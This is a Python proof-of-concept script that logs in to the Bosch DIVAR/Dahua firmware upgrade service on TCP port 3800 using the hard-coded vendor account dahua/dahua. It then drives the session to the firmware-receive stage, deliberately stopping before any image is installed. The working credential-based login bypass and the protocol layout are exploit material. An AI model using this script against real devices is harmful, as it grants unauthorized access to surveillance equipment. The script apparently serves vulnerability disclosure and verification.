#!/usr/bin/env python3
"""PoC: log in to the Bosch/Dahua upgrade service (busybox applet `upgraded`, TCP 3800) with the
hard-coded vendor account dahua/dahua and drive the session up to the firmware-receive stage.

B11-18 - Bosch DIVAR network V3.0.0.R.20190709 (verified in QEMU, see README "Emulation Verification").
Default mode is harmless: it logs in, announces a 64-byte "transfer", sends 64 filler bytes and then
stops WITHOUT the "End" package, so nothing is installed or flashed. --end would hand the buffer to
the installer and is deliberately not implemented.

Usage:  python3 -I poc_3800_login.py <host> <port> [--user dahua] [--password dahua] [--cmd 10|a0]
"""
import argparse, socket, struct, sys, time


def hdr(cmd, body=b'', tag=b'', total=None):
    """32-byte protocol header (+body): [0]=cmd, [4:8]=body length LE, [0xa:0xf]=tag, [0x1c:0x20]=total."""
    h = bytearray(struct.pack('<BBBBI', cmd, 0, 0, 0, len(body)) + b'\0' * 24)
    h[0xa:0xa + len(tag)] = tag
    if total is not None:
        h[0x1c:0x20] = struct.pack('<I', total)
    return bytes(h) + body


def recvn(s, n=32, wait=25):
    s.settimeout(wait)
    buf = b''
    try:
        while len(buf) < n:
            d = s.recv(4096)
            if not d:
                break
            buf += d
    except socket.timeout:
        pass
    return buf


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('host')
    ap.add_argument('port', type=int)
    ap.add_argument('--user', default='dahua')
    ap.add_argument('--password', default='dahua')
    ap.add_argument('--cmd', default='10', help='login command byte: 10 or a0')
    a = ap.parse_args()
    user, pw = a.user.encode()[:8], a.password.encode()[:8]
    login = hdr(int(a.cmd, 16))
    login = login[:8] + user.ljust(8, b'\0') + pw.ljust(8, b'\0') + login[24:]   # user @8, password @0x10
    payload = b'DH\x03\x04' + b'\xa5' * 60                                        # 64 filler bytes, no real image

    s = socket.create_connection((a.host, a.port), timeout=10)
    s.sendall(login)
    r = recvn(s)
    ok = len(r) == 32 and r[8] == 0
    print('[1] login user=%s password=%s cmd=0x%s -> %s  reply=%s' % (
        a.user, a.password, a.cmd, 'SUCCESS' if ok else 'REFUSED', r.hex()))
    if not ok:
        return 1
    s.sendall(hdr(0xc7, tag=b'start', total=len(payload)))
    r = recvn(s)
    print('[2] "start" (total=%d) -> %s  reply=%s' % (len(payload), 'ACK' if r[:1] == b'\xba' else 'no ack', r.hex()))
    s.sendall(hdr(0xc7, payload))
    time.sleep(2)
    print('[3] sent %d data bytes; no "End" package is sent, so the installer is not started' % len(payload))
    s.close()
    return 0


if __name__ == '__main__':
    sys.exit(main())
